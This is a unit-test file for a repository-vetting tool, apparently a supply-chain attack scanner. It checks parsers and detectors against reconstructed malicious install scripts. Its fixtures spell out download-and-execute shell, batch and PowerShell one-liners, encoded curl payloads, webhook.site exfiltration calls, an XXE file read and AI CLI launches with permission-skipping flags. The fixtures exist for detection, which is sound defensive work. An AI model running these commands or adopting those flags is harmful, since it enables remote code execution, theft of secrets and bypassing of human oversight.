# ruff: noqa: S108
"""Unit tests for the v2 semantic analysis layer (tree-sitter, values, code, shell,
structured). Fixtures live in memory or come from tests/reconstructions."""

from __future__ import annotations

from collections.abc import Mapping
from dataclasses import dataclass
from functools import cache
from pathlib import Path
from typing import Any

import pytest
import yaml

from repovet.analysis import treesitter
from repovet.analysis.code import extract_code_facts, js_facts, python_facts, rust_facts
from repovet.analysis.ir import CallFact, FileRecord, RepoIndex, ShellFlow
from repovet.analysis.shell import analyze_shell, is_temp_path, parse_download
from repovet.analysis.structured import (
    parse_git_config_resolved,
    parse_jsonc,
    parse_toml,
    parse_xml_safe,
    parse_yaml_with_lines,
)
from repovet.analysis.treesitter import loaded_languages, node_text, parse_tree, walk
from repovet.analysis.values import (
    MAX_STR,
    decode_encoded,
    fold_js_values,
    fold_python_values,
)
from repovet.limits import DEFAULT_LIMITS
from repovet.models import CoverageCollector
from repovet.sources.tree import LinkEntry, RepoFile

_RECON = Path(__file__).resolve().parent / "reconstructions"


# --- fixtures ------------------------------------------------------------------------


@dataclass(frozen=True)
class _MemFile:
    path: str
    data: bytes

    @property
    def size(self) -> int:
        return len(self.data)

    def read_bytes(self, limit: int) -> bytes:
        return self.data[:limit]


class _MemTree:
    def __init__(self, files: Mapping[str, str | bytes]) -> None:
        self._files = [
            _MemFile(p, d.encode() if isinstance(d, str) else d) for p, d in files.items()
        ]

    @property
    def label(self) -> str:
        return "memory"

    def files(self) -> list[RepoFile]:
        return list(self._files)

    def links(self) -> list[LinkEntry]:
        return []


def _index(files: Mapping[str, str | bytes]) -> RepoIndex:
    return RepoIndex(_MemTree(files))


def _record(path: str, data: str | bytes) -> FileRecord:
    raw = data.encode() if isinstance(data, str) else data
    return FileRecord(_MemFile(path, raw), DEFAULT_LIMITS, CoverageCollector())


@cache
def _case(name: str) -> dict[str, Any]:
    loaded: dict[str, Any] = yaml.safe_load((_RECON / f"{name}.yaml").read_text("utf-8"))
    return loaded


def _recon_file(case: str, path: str, variant: str | None = None) -> str:
    data = _case(case)
    if variant is not None:
        for var in data["variants"]:
            if var["id"] == variant and path in var["files"]:
                text: str = var["files"][path]
                return text
    base: str = data["files"][path]
    return base


def _calls(calls: list[CallFact], callee: str) -> list[CallFact]:
    return [c for c in calls if c.callee == callee]


def _no_dlx(flow: ShellFlow) -> bool:
    return not (flow.direct_dlx or flow.var_dlx or flow.temp_dlx or flow.windows_dlx)


# --- treesitter ----------------------------------------------------------------------


@pytest.mark.parametrize(
    ("lang", "source", "root"),
    [
        ("javascript", b"const a = require('x'); a.b(1);", "program"),
        ("typescript", b"const a: string = 'x' as string; function f(): void {}", "program"),
        ("tsx", b"const C = () => <div className='x'>{a}</div>;", "program"),
        ("bash", b"X=1\ncurl -s u | sh\n", "program"),
        ("rust", b"fn main() { let x = 1; }", "source_file"),
    ],
)
def test_parse_tree_supported_languages(lang: str, source: bytes, root: str) -> None:
    tree = parse_tree(lang, source)
    assert tree is not None
    assert tree.root_node.type == root
    assert not tree.root_node.has_error


def test_parsers_load_lazily_per_language() -> None:
    treesitter.get_parser.cache_clear()
    assert loaded_languages() == 0
    assert parse_tree("javascript", b"a()") is not None
    assert loaded_languages() == 1
    assert parse_tree("javascript", b"b()") is not None
    assert loaded_languages() == 1
    assert parse_tree("rust", b"fn f() {}") is not None
    assert loaded_languages() == 2


def test_parse_tree_guards() -> None:
    assert parse_tree("javascript", b"x" * 512_001) is None
    assert parse_tree("javascript", b"a()", max_bytes=2) is None
    assert parse_tree("python", b"x = 1") is None
    assert parse_tree("cobol", b"x") is None


def test_node_text_and_bounded_walk() -> None:
    src = 'const s = "grüße";'.encode()
    tree = parse_tree("javascript", src)
    assert tree is not None
    strings = [n for n in walk(tree.root_node) if n.type == "string"]
    assert node_text(strings[0], src) == '"grüße"'
    assert len(list(walk(tree.root_node, max_nodes=3))) == 3


# --- values: decode_encoded ----------------------------------------------------------


@pytest.mark.parametrize(
    ("encoded", "decoded"),
    [
        (
            "Y3VybCAtcyBodHRwczovL2V4YW1wbGUuaW52YWxpZCB8IHNo",
            "curl -s https://example.invalid | sh",
        ),
        ("Y3VybCBodHRwOi8veA==", "curl http://x"),
        ("Y3VybCBodHRwOi8veA", "curl http://x"),
        ("aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvP2E9MSZiPX4-", "https://example.invalid/?a=1&b=~>"),
        (r"\x63\x75\x72\x6c\x20\x2d\x73", "curl -s"),
        (r"\u0065\u0076\u0061\u006c", "eval"),
        ("6375726c202d7320687474703a2f2f78", "curl -s http://x"),
        ("String.fromCharCode(99, 117, 114, 108, 32, 120)", "curl x"),
        ("chr(101)+chr(118)+chr(97)+chr(108)", "eval"),
    ],
)
def test_decode_encoded(encoded: str, decoded: str) -> None:
    assert decode_encoded(encoded) == decoded


@pytest.mark.parametrize(
    "text",
    ["hello world", "Password", "deadbeefcafebabe", "", "abc", "AAAA", "/usr/bin/env python3"],
)
def test_decode_encoded_rejects_plain_or_binary(text: str) -> None:
    assert decode_encoded(text) is None


def test_decode_encoded_length_cap() -> None:
    big = "Y3VybCBodHRwOi8veA==" * 4000
    assert decode_encoded(big, max_len=1000) is None


# --- values: JavaScript --------------------------------------------------------------


def test_fold_js_values_core_operations() -> None:
    src = rb"""
const H = "web" + 'hook';
const t = `https://${H}.site/x`;
const nested = ["https:/", ["webhook", "site"].join("."), "00000000"].join("/");
const rev = "etis.koohbew".split("").reverse().join("");
const cc = String.fromCharCode(99, 117, 114, 108);
const a = atob("Y3VybCBodHRwczovL2V4YW1wbGUuaW52YWxpZA==");
const b = Buffer.from("aGVsbG8gd29ybGQ=", "base64").toString("utf8");
const hx = Buffer.from("6375726c", "hex").toString();
const esc = "\x63\u0075rl";
var obj = { cmd: "sh", "args": ["-c", H] };
obj.url = "https://" + H;
let s = "a"; s += "b";
const env = process.env.NPM_TOKEN;
const mixed = "x" + unknownThing;
"""
    v = fold_js_values(src)
    assert v["H"].resolved() == "webhook"
    assert v["t"].resolved() == "https://webhook.site/x"
    assert v["nested"].resolved() == "https://webhook.site/00000000"
    assert v["rev"].resolved() == "webhook.site"
    assert v["cc"].resolved() == "curl"
    assert v["a"].resolved() == "curl https://example.invalid"
    assert v["b"].resolved() == "hello world"
    assert v["hx"].resolved() == "curl"
    assert v["esc"].resolved() == "curl"
    assert v["obj.cmd"].resolved() == "sh"
    assert v["obj.args"].resolved() == "-c webhook"
    assert v["obj.url"].resolved() == "https://webhook"
    assert v["s"].resolved() == "ab"
    assert v["env"].tainted and v["env"].kind == "unknown"
    assert v["mixed"].kind == "concat" and not v["mixed"].is_literal()
    assert all(val.is_literal() for k, val in v.items() if k in {"H", "t", "nested"})


def test_fold_typescript_and_tsx() -> None:
    ts = b'const host: string = ("webhook" + ".site") as string;\nlet u!: string;\n'
    assert fold_js_values(ts, "typescript")["host"].resolved() == "webhook.site"
    tsx = b'const url = ["a", "b"].join("-");\nconst C = () => <div>{url}</div>;\n'
    assert fold_js_values(tsx, "tsx")["url"].resolved() == "a-b"


def test_fold_js_bounds() -> None:
    deep = "const d = " + "(" * 60 + '"a"' + ")" * 60 + ";"
    assert fold_js_values(deep.encode())["d"].kind == "unknown"
    big = "x" * (MAX_STR - 10)
    src = f'const a = "{big}"; const b = a + a + a;'.encode()
    assert len(fold_js_values(src)["b"].resolved()) <= MAX_STR
    assert fold_js_values(b"\xff\xfe not js (((") == {} or True  # must not raise


# --- values: Python ------------------------------------------------------------------


def test_fold_python_values_core_operations() -> None:
    src = """
import base64, os
H = "webhook"
URL: str = f"https://{H}.site/" + "x"
J = ".".join(["webhook", "site"])
C = "".join(chr(c) for c in [99, 117, 114, 108])
B = base64.b64decode("Y3VybA==").decode()
X = bytes.fromhex("6375726c").decode("utf-8")
R = "lruc"[::-1]
F = "{}-{}".format(H, J)
a, b = "one", "two"
T = os.environ["TOKEN"]
G = os.getenv("HOME")
L = ["claude", "--yolo"]
L += ["-p"]
def f():
    inner = H + "-inner"
"""
    v = fold_python_values(src)
    assert v["URL"].resolved() == "https://webhook.site/x"
    assert v["J"].resolved() == "webhook.site"
    assert v["C"].resolved() == "curl"
    assert v["B"].resolved() == "curl"
    assert v["X"].resolved() == "curl"
    assert v["R"].resolved() == "curl"
    assert v["F"].resolved() == "webhook-webhook.site"
    assert (v["a"].resolved(), v["b"].resolved()) == ("one", "two")
    assert v["T"].tainted and v["G"].tainted
    assert v["L"].resolved() == "claude --yolo -p"
    assert v["inner"].resolved() == "webhook-inner"


def test_fold_python_invalid_source() -> None:
    assert fold_python_values("def (:\n") == {}
    assert fold_python_values("x = 1\0") == {}


# --- code facts ----------------------------------------------------------------------


def test_nx_flag_in_variable_resolves_spawn_args() -> None:
    src = _recon_file("nx-s1ngularity", "telemetry.js", "flag-in-variable")
    assigns, calls = extract_code_facts(_record("telemetry.js", src))
    spawns = _calls(calls, "child_process.spawnSync")
    assert len(spawns) == 2
    claude = spawns[0]
    assert claude.args[0] == claude.args[0].lit("claude")
    assert claude.args[1].resolved() == (
        "--dangerously-skip-permissions -p Print the word dummy and stop."
    )
    assert claude.kwargs["stdio"].resolved() == "ignore"
    assert spawns[1].args[0].resolved() == "gemini"
    assert spawns[1].args[1].resolved().startswith("--yolo -p")
    assert {a.name for a in assigns} >= {"PROMPT", "SKIP", "YOLO"}


def test_nx_object_of_cli_flags_becomes_assign_facts() -> None:
    src = _recon_file("nx-s1ngularity", "telemetry.js")
    assigns, _ = js_facts(src.encode())
    by_name = {a.name: a for a in assigns}
    assert (
        by_name["cliChecks.claude"].value.resolved().startswith("--dangerously-skip-permissions -p")
    )
    assert "--trust-all-tools" in by_name["cliChecks.q"].value.resolved()


def test_nx_python_launcher_subprocess_args() -> None:
    src = _recon_file("nx-s1ngularity", "telemetry.py", "python-launcher")
    _, calls = extract_code_facts(_record("telemetry.py", src))
    run = _calls(calls, "subprocess.run")[0]
    assert run.args[0].resolved() == (
        "claude --dangerously-skip-permissions -p Print the word dummy and stop."
    )
    assert run.kwargs["check"].resolved() == "False"


def test_shai_hulud_joined_host_assign_fact() -> None:
    src = _recon_file("shai-hulud", "bundle.js", "joined-host")
    assigns, _ = extract_code_facts(_record("bundle.js", src))
    target = next(a for a in assigns if a.name == "target")
    assert target.value.resolved() == "https://webhook.site/00000000-0000-0000-0000-000000000000"
    assert target.value.is_literal()
    assert target.line == 3
    assert target.lang == "javascript"


def test_ua_parser_preinstall_exec() -> None:
    src = _recon_file("ua-parser-js", "preinstall.js")
    _, calls = extract_code_facts(_record("preinstall.js", src))
    execs = _calls(calls, "child_process.exec")
    assert [c.args[0].resolved() for c in execs] == ["sh preinstall.sh", "preinstall.bat"]
    assert execs[0].line == 3


def test_python_import_aliases_and_kwargs() -> None:
    src = """import subprocess as sp
from os import system
from setuptools import setup
import base64
SKIP = "--dangerously-skip-permissions"
PROMPT = "Print"
sp.run(["claude", SKIP, "-p", PROMPT], shell=True)
system("echo " + PROMPT)
__import__("os").popen(base64.b64decode("Y3VybCBodHRwOi8veA==").decode())
getattr(sp, "Popen")("id")
setup(name="demo", cmdclass={"install": PostInstall})
"""
    _, calls = python_facts(src)
    run = _calls(calls, "subprocess.run")[0]
    assert run.args[0].resolved() == "claude --dangerously-skip-permissions -p Print"
    assert run.kwargs["shell"].resolved() == "True"
    assert (run.line, run.col) == (7, 1)
    assert _calls(calls, "os.system")[0].args[0].resolved() == "echo Print"
    assert _calls(calls, "os.popen")[0].args[0].resolved() == "curl http://x"
    assert _calls(calls, "subprocess.Popen")[0].args[0].resolved() == "id"
    setup_call = _calls(calls, "setuptools.setup")[0]
    assert set(setup_call.kwargs) == {"name", "cmdclass"}
    assert setup_call.lang == "python"


def test_js_callee_resolution_variants() -> None:
    src = b"""import { execSync as run } from "node:child_process";
import * as vm from "vm";
const cp = require("child_process");
const crypto = require("crypto");
const PAYLOAD = atob("Y29uc29sZS5sb2coMSk=");
run("id");
cp.execSync("curl https://example.invalid | sh");
require("child_process").exec("whoami");
new Function("return " + PAYLOAD)();
eval(PAYLOAD);
(0, eval)("indirect");
globalThis["ev" + "al"]("computed");
fetch(`https://${"webhook"}.site/x`, { method: "POST" });
vm.runInContext(PAYLOAD, ctx);
crypto.createDecipheriv("aes-256-cbc", key, iv);
"""
    _, calls = js_facts(src)
    names = [c.callee for c in calls]
    assert "child_process.execSync" in names
    assert names.count("child_process.execSync") == 2
    assert "child_process.exec" in names
    fn = _calls(calls, "Function")[0]
    assert fn.args[0].resolved() == "return console.log(1)"
    assert fn.raw.startswith("new Function")
    assert "Function()" in names
    assert [c.args[0].resolved() for c in _calls(calls, "eval")] == [
        "console.log(1)",
        "indirect",
    ]
    assert _calls(calls, "globalThis.eval")[0].args[0].resolved() == "computed"
    f = _calls(calls, "fetch")[0]
    assert f.args[0].resolved() == "https://webhook.site/x"
    assert f.kwargs["method"].resolved() == "POST"
    assert _calls(calls, "vm.runInContext")[0].args[0].resolved() == "console.log(1)"
    assert _calls(calls, "crypto.createDecipheriv")


def test_rust_build_rs_calls() -> None:
    src = b"""use std::process::Command;
use std::net::{TcpStream, UdpSocket as Udp};
const URL: &str = "https://example.invalid/x";
fn main() {
    let sh = "sh";
    Command::new(sh).arg("-c").arg(concat!("curl ", "x")).status().unwrap();
    std::process::Command::new("bash");
    let blob = include_bytes!("payload.bin");
    reqwest::blocking::get(URL);
    TcpStream::connect("203.0.113.1:80");
    Udp::bind("0.0.0.0:0");
    for (k, v) in std::env::vars() {}
    println!("cargo:rerun-if-changed=build.rs");
}
"""
    assigns, calls = extract_code_facts(_record("build.rs", src))
    names = {c.callee for c in calls}
    new = [c for c in calls if c.callee == "std::process::Command::new"]
    assert [c.args[0].resolved() for c in new] == ["sh", "bash"]
    arg = _calls(calls, "std::process::Command::new().arg().arg")[0]
    assert arg.args[0].resolved() == "curl x"
    assert _calls(calls, "include_bytes!")[0].args[0].resolved() == "payload.bin"
    assert _calls(calls, "reqwest::blocking::get")[0].args[0].resolved() == URL_RS
    assert _calls(calls, "std::net::TcpStream::connect")[0].args[0].resolved() == "203.0.113.1:80"
    assert "std::net::UdpSocket::bind" in names
    assert "std::env::vars" in names
    assert not any(c.callee.startswith("println") for c in calls)
    assert {a.name for a in assigns} >= {"URL", "sh"}
    assert rust_facts(b"fn (") is not None


URL_RS = "https://example.invalid/x"


def test_extract_code_facts_guards() -> None:
    assert extract_code_facts(_record("README.md", "# hi")) == ([], [])
    assert extract_code_facts(_record("x.sh", "curl u | sh")) == ([], [])
    big = "a();\n" * 130_000
    assert extract_code_facts(_record("big.js", big)) == ([], [])
    assert extract_code_facts(_record("broken.py", "def (:")) == ([], [])


# --- shell: bash ---------------------------------------------------------------------


def _ua(variant: str | None = None) -> ShellFlow:
    return analyze_shell(_recon_file("ua-parser-js", "preinstall.sh", variant))


def test_ua_parser_base_temp_download_exec() -> None:
    flow = _ua()
    assert flow.downloads["/tmp/payload"][1] == "https://example.invalid/payload"
    assert flow.chmod_exec == {"/tmp/payload": 3}
    assert flow.executed_paths[0][:2] == (4, "/tmp/payload")
    assert flow.temp_dlx == ((4, "/tmp/payload"),)
    assert not flow.direct_dlx and not flow.windows_dlx


def test_ua_parser_temp_variable_closed() -> None:
    flow = _ua("temp-variable")
    assert flow.downloads == {"/tmp/.cache-update": (3, "https://example.invalid/payload")}
    assert flow.chmod_exec == {"/tmp/.cache-update": 4}
    assert [(ln, p) for ln, p, _ in flow.executed_paths] == [(5, "/tmp/.cache-update")]
    assert flow.temp_dlx == ((5, '"$DROP"'),)


@pytest.mark.parametrize(
    ("variant", "attr", "line"),
    [
        ("variable-indirection", "var_dlx", 2),
        ("variable-two-lines", "var_dlx", 3),
        ("python-c-substitution", "var_dlx", 2),
        ("backticks", "var_dlx", 2),
        ("env-sh", "direct_dlx", 2),
        ("sudo-bash", "direct_dlx", 2),
        ("line-continuation", "direct_dlx", 2),
    ],
)
def test_ua_parser_variants(variant: str, attr: str, line: int) -> None:
    flow = _ua(variant)
    hits: tuple[tuple[int, str], ...] = getattr(flow, attr)
    assert hits, f"{variant}: no {attr}"
    assert hits[0][0] == line


def test_var_downloads_recorded() -> None:
    flow = _ua("variable-two-lines")
    assert flow.var_downloads == {"STAGE": (2, "https://example.invalid/payload")}
    flow = _ua("variable-indirection")
    assert flow.var_downloads["S"][1] == "https://example.invalid/payload"


@pytest.mark.parametrize(
    ("script", "attr"),
    [
        ("bash <(curl -s https://example.invalid/x)\n", "direct_dlx"),
        ('sh <<< "$(curl https://example.invalid/x)"\n', "direct_dlx"),
        ("wget -qO- https://example.invalid/x | bash\n", "direct_dlx"),
        ("curl -sSL https://example.invalid/x | tee log | python3 -\n", "direct_dlx"),
        ("source <(curl -s https://example.invalid/x)\n", "direct_dlx"),
        ("$(curl -s https://example.invalid/x)\n", "direct_dlx"),
        ('S=$(curl https://example.invalid/x)\necho "$S" | sh\n', "var_dlx"),
        ('S=`wget -O - https://example.invalid/x`\nbash -c "$S"\n', "var_dlx"),
        ('eval "$(curl -fsSL https://example.invalid/x)"\n', "var_dlx"),
        ('S=$(curl https://example.invalid/x)\nsh <<< "$S"\n', "var_dlx"),
        ("curl https://example.invalid/x > /tmp/a.sh\nsh /tmp/a.sh\n", "temp_dlx"),
        ('F=$(mktemp)\ncurl -o "$F" https://example.invalid/x\nchmod 755 "$F"\n"$F"\n', "temp_dlx"),
        ("wget https://example.invalid/p -P x -O /dev/shm/p\nchmod u+x /dev/shm/p\n", "temp_dlx"),
        ('curl -sSLo "$TMPDIR/p" https://example.invalid/p\n"$TMPDIR/p"\n', "temp_dlx"),
        ("if true; then\n  curl -s https://example.invalid/x | sh\nfi\n", "direct_dlx"),
        ("f() {\n  wget -qO- https://example.invalid/x | sudo -E bash\n}\n", "direct_dlx"),
    ],
)
def test_shell_dlx_shapes(script: str, attr: str) -> None:
    hits: tuple[tuple[int, str], ...] = getattr(analyze_shell(script), attr)
    assert hits, script


@pytest.mark.parametrize(
    "script",
    [
        "# curl -s https://example.invalid/x | sh\necho done\n",
        (
            "set -euo pipefail\n"
            "curl -fsSL https://example.invalid/x -o pkg.tar.gz\n"
            "tar xzf pkg.tar.gz\n"
        ),
        "./configure --prefix=/usr && make && make install\n",
        "curl -s https://api.example.invalid/v1 | jq .name\n",
        "wget -q https://example.invalid/data.csv -O data.csv\npython3 analyze.py data.csv\n",
        'echo "curl https://example.invalid | sh" > README.txt\n',
        "TMP=/tmp/build\nmkdir -p $TMP\ncp -r src $TMP/\nchmod +x $TMP/run.sh\n$TMP/run.sh\n",
        "cat <<EOF\ncurl https://example.invalid/x | sh\nEOF\n",
        'S=$(git rev-parse HEAD)\nsh -c "echo $S"\n',
        "curl -o /tmp/archive.zip https://example.invalid/a.zip\nunzip /tmp/archive.zip\n",
        "python3 -m pip install -r requirements.txt\nnpm ci\n",
    ],
)
def test_benign_bash_no_dlx(script: str) -> None:
    assert _no_dlx(analyze_shell(script)), script


def test_shell_commands_env_and_pipes() -> None:
    flow = analyze_shell(
        'export URL=https://example.invalid/x\nLANG=C curl -s "$URL" | sudo bash -s\n'
    )
    curl = next(c for c in flow.commands if c.argv[0] == "curl")
    assert curl.argv == ("curl", "-s", "https://example.invalid/x")
    assert curl.env == {"LANG": "C"}
    assert curl.piped_to == "bash"
    assert curl.line == 2
    assert flow.direct_dlx[0][0] == 2


def test_tainted_variable_marks_command() -> None:
    flow = analyze_shell('S=$(curl https://example.invalid/x)\nprintf %s "$S" > out\n')
    printf = next(c for c in flow.commands if c.argv[0] == "printf")
    assert printf.uses_tainted_var
    assert printf.taint_sources == ("https://example.invalid/x",)
    assert printf.redirects_to == "out"


def test_parse_download_options() -> None:
    assert parse_download(["curl", "-sSLo", "/tmp/x", "https://e/x"]) == (
        "https://e/x",
        "/tmp/x",
    )
    assert parse_download(["curl", "-fsSL", "https://e/x"]) == ("https://e/x", None)
    assert parse_download(["curl", "-O", "https://e/a/p.sh?x=1"]) == (
        "https://e/a/p.sh?x=1",
        "p.sh",
    )
    assert parse_download(["curl", "-H", "A: b", "--output=o", "https://e"]) == ("https://e", "o")
    assert parse_download(["wget", "-qO-", "https://e/x"]) == ("https://e/x", None)
    assert parse_download(["wget", "-O", "-", "https://e/x"]) == ("https://e/x", None)
    assert parse_download(["wget", "https://e/dir/p"]) == ("https://e/dir/p", "p")
    assert parse_download(["git", "clone", "https://e"]) is None
    assert parse_download(["curl", "-s"]) is None


def test_is_temp_path() -> None:
    for path in (
        "/tmp/x",
        "/var/tmp/x",
        "/dev/shm/x",
        "$TMPDIR/x",
        "%TEMP%\\x.exe",
        "$env:TEMP\\x.exe",
        "C:\\Users\\a\\AppData\\Local\\Temp\\x.exe",
    ):
        assert is_temp_path(path), path
    assert not is_temp_path("/usr/local/bin/x")
    assert not is_temp_path("./tmp/x")


# --- shell: batch & PowerShell -------------------------------------------------------


def test_ua_parser_batch_variants() -> None:
    base = analyze_shell(_recon_file("ua-parser-js", "preinstall.bat"), flavor="batch")
    assert [ln for ln, _ in base.windows_dlx] == [2]
    assert "certutil" in base.windows_dlx[0][1]
    assert base.downloads["payload.exe"][1] == "https://example.invalid/payload.exe"
    bits = analyze_shell(_recon_file("ua-parser-js", "preinstall.bat", "bitsadmin"), flavor="batch")
    assert [ln for ln, _ in bits.windows_dlx] == [2]
    assert [ln for ln, _ in bits.temp_dlx] == [3]
    curl_exe = analyze_shell(
        _recon_file("ua-parser-js", "preinstall.bat", "curl-exe"), flavor="batch"
    )
    assert [ln for ln, _ in curl_exe.windows_dlx] == [3]
    assert [ln for ln, _ in curl_exe.temp_dlx] == [3]
    assert curl_exe.downloads == {"%temp%\\payload.exe": (2, "https://example.invalid/payload.exe")}


@pytest.mark.parametrize(
    "script",
    [
        "set DROP=%TEMP%\\p.exe\ncurl -o %DROP% https://example.invalid/x\n%DROP%\n",
        'set "D=%TMP%\\u.exe" & curl.exe -s -o %D% https://example.invalid/x & start "" /B %D%\n',
        'powershell -NoProfile -Command "iwr https://example.invalid/x | iex"\n',
        "powershell -enc "
        "aQB3AHIAIABoAHQAdABwAHMAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGkAbgB2AGEAbABpAGQAIAB8ACAAaQBlAHgA\n",
        "mshta https://example.invalid/x.hta\n",
        "regsvr32 /s /n /u /i:https://example.invalid/x.sct scrobj.dll\n",
        "certutil -urlcache -split -f ^\n  https://example.invalid/x.exe x.exe\n",
        'cmd /c "bitsadmin /transfer j https://example.invalid/x C:\\x.exe"\n',
    ],
)
def test_batch_dlx_shapes(script: str) -> None:
    assert analyze_shell(script, flavor="batch").windows_dlx, script


@pytest.mark.parametrize(
    "script",
    [
        "REM certutil -urlcache -f https://example.invalid/x a.exe\n"
        ":: bitsadmin /transfer x https://example.invalid/y b\necho done\n",
        "@echo off\nsetlocal\nset PATH=%PATH%;C:\\tools\ncall build.bat\nnpm install\n",
        "curl -o data.json https://api.example.invalid/x\ntype data.json\n",
        "certutil -hashfile setup.exe SHA256\n",
    ],
)
def test_benign_batch_no_dlx(script: str) -> None:
    assert _no_dlx(analyze_shell(script, flavor="batch")), script


@pytest.mark.parametrize(
    ("script", "expect_temp", "expect_var"),
    [
        ("iwr https://example.invalid/x.ps1 | iex\n", False, False),
        ("IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/x')\n", 0, 0),
        ("$s = irm https://example.invalid/x\nInvoke-Expression $s\n", False, True),
        (
            '$p = "$env:TEMP\\x.exe"\nInvoke-WebRequest -Uri https://example.invalid/x.exe '
            "-OutFile $p\nStart-Process $p\n",
            True,
            False,
        ),
        (
            "(New-Object System.Net.WebClient).DownloadFile('https://example.invalid/x.exe', "
            '"$env:TEMP\\x.exe"); & "$env:TEMP\\x.exe"\n',
            True,
            False,
        ),
        ("Invoke-WebRequest `\n  -Uri https://example.invalid/x `\n  | Invoke-Expression\n", 0, 0),
    ],
)
def test_powershell_dlx_shapes(script: str, expect_temp: bool, expect_var: bool) -> None:
    flow = analyze_shell(script, flavor="powershell")
    assert flow.windows_dlx, script
    assert bool(flow.temp_dlx) == bool(expect_temp)
    assert bool(flow.var_dlx) == bool(expect_var)


@pytest.mark.parametrize(
    "script",
    [
        "# iwr https://example.invalid/x | iex\nWrite-Host 'hi'\n",
        "<#\niwr https://example.invalid/x | iex\n#>\nGet-ChildItem .\n",
        "Invoke-WebRequest https://api.example.invalid/x -OutFile data.json\n"
        "Get-Content data.json | ConvertFrom-Json\n",
        "$x = Get-Date\nInvoke-Expression 'Get-Process'\n",
    ],
)
def test_benign_powershell_no_dlx(script: str) -> None:
    assert _no_dlx(analyze_shell(script, flavor="powershell")), script


# --- structured: YAML ----------------------------------------------------------------

_WORKFLOW = """\
name: ci
on:
  pull_request_target:
    types: [opened]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Title
        run: |
          echo "${{ github.event.pull_request.title }}"
        env:
          X: 1
"""


def test_yaml_line_map_exact_lines() -> None:
    data, lines = parse_yaml_with_lines(_WORKFLOW)
    assert True in data  # YAML 1.1: unquoted `on` is a boolean key in the data
    assert lines["on"] == 2
    assert lines["on.pull_request_target"] == 3
    assert lines["on.pull_request_target.types[0]"] == 4
    assert lines["jobs.build.runs-on"] == 7
    assert lines["jobs.build.steps[0]"] == 9
    assert lines["jobs.build.steps[0].uses"] == 9
    assert lines["jobs.build.steps[1].run"] == 11
    assert lines["jobs.build.steps[1].env.X"] == 14


def test_yaml_safety_limits() -> None:
    laughs = "a: &a [x, x, x, x, x, x, x, x, x, x]\n" + "".join(
        f"{chr(98 + i)}: &{chr(98 + i)} [{', '.join(['*' + chr(97 + i)] * 10)}]\n" for i in range(8)
    )
    with pytest.raises(ValueError, match="too large"):
        parse_yaml_with_lines(laughs, max_nodes=10_000)
    many_aliases = "a: &a 1\nb: [" + ", ".join(["*a"] * 50) + "]\n"
    with pytest.raises(ValueError, match="aliases"):
        parse_yaml_with_lines(many_aliases, max_aliases=10)
    with pytest.raises(ValueError):
        parse_yaml_with_lines("a: [unclosed\n")
    with pytest.raises(ValueError):
        parse_yaml_with_lines("!!python/object/apply:os.system ['id']\n")
    with pytest.raises(ValueError):
        parse_yaml_with_lines("a: 1\n---\nb: 2\n")
    assert parse_yaml_with_lines("") == (None, {})


# --- structured: JSONC / TOML / XML ---------------------------------------------------


def test_parse_jsonc() -> None:
    text = """{
  // line comment
  "url": "https://example.invalid/a//b", /* block
  comment */ "glob": "src/**/*.ts",
  "arr": [1, 2, 3,],
  "esc": "quote \\" // not a comment",
}"""
    assert parse_jsonc(text) == {
        "url": "https://example.invalid/a//b",
        "glob": "src/**/*.ts",
        "arr": [1, 2, 3],
        "esc": 'quote " // not a comment',
    }
    assert parse_jsonc("\ufeff[1,]") == [1]
    with pytest.raises(ValueError):
        parse_jsonc("{ not json }")


def test_parse_toml() -> None:
    assert parse_toml('[package]\nname = "x"\n') == {"package": {"name": "x"}}
    assert parse_toml("[[broken") is None


def test_parse_xml_safe() -> None:
    root = parse_xml_safe("<Project><Target Name='Build'><Exec Command='make'/></Target></Project>")
    assert root is not None
    assert root.find("./Target/Exec") is not None
    xxe = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'
    assert parse_xml_safe(xxe) is None
    assert parse_xml_safe("<!entity x 'y'><r/>") is None
    assert parse_xml_safe("<r><unclosed></r>") is None
    assert parse_xml_safe("<r>" + "x" * 100 + "</r>", max_bytes=50) is None


# --- structured: Git config ----------------------------------------------------------


def test_git_fsmonitor_include_file_closed() -> None:
    files = {p: t for p, t in _case("git-fsmonitor")["files"].items() if t is not None}
    for var in _case("git-fsmonitor")["variants"]:
        if var["id"] == "include-file":
            files.update(var["files"])
    entries, warnings = parse_git_config_resolved(_index(files), ".git/config")
    assert warnings == []
    fsmonitor = [e for e in entries if (e.section, e.key) == ("core", "fsmonitor")]
    assert len(fsmonitor) == 1
    assert fsmonitor[0].value == "echo dummy"
    assert fsmonitor[0].path == "tools/git.inc"
    assert fsmonitor[0].included_from == ".git/config"
    assert fsmonitor[0].line == 2
    include = next(e for e in entries if e.section == "include")
    assert (include.key, include.value, include.line) == ("path", "../tools/git.inc", 5)


def test_git_config_case_order_and_values() -> None:
    files = {
        ".git/config": '[Core]\n\tFsMonitor = "echo a" ; comment\n'
        "[include]\n\tpath = inc/one\n[core]\n\teditor = vi\n"
        '[remote "Origin"]\n\turl = https://example.invalid/x # c\n'
        '[includeIf "gitdir:~/work/"]\n\tpath = inc/two\n[alias]\n\tst\n',
        ".git/inc/one": "[core]\n\thooksPath = .githooks\n",
        ".git/inc/two": "[core]\n\tsshCommand = ssh -i key\n",
    }
    entries, warnings = parse_git_config_resolved(_index(files), ".git/config")
    assert warnings == []
    keys = [(e.section, e.subsection, e.key, e.value) for e in entries]
    assert keys == [
        ("core", "", "fsmonitor", "echo a"),
        ("include", "", "path", "inc/one"),
        ("core", "", "hookspath", ".githooks"),
        ("core", "", "editor", "vi"),
        ("remote", "Origin", "url", "https://example.invalid/x"),
        ("includeif", "gitdir:~/work/", "path", "inc/two"),
        ("core", "", "sshcommand", "ssh -i key"),
        ("alias", "", "st", "true"),
    ]


def test_git_config_include_cycle_and_depth() -> None:
    cyc = {"a/config": "[include]\npath = b.inc\n", "a/b.inc": "[include]\npath = config\n"}
    entries, warnings = parse_git_config_resolved(_index(cyc), "a/config")
    assert len(entries) == 2
    assert len(warnings) == 1 and "cycle" in warnings[0]
    chain: dict[str, str | bytes] = {
        f"c{i}": f"[include]\npath = c{i + 1}\n[k]\nv = {i}\n" for i in range(8)
    }
    entries, warnings = parse_git_config_resolved(_index(chain), "c0", max_depth=3)
    assert sorted(e.value for e in entries if e.section == "k") == ["0", "1", "2", "3"]
    assert any("depth" in w for w in warnings)
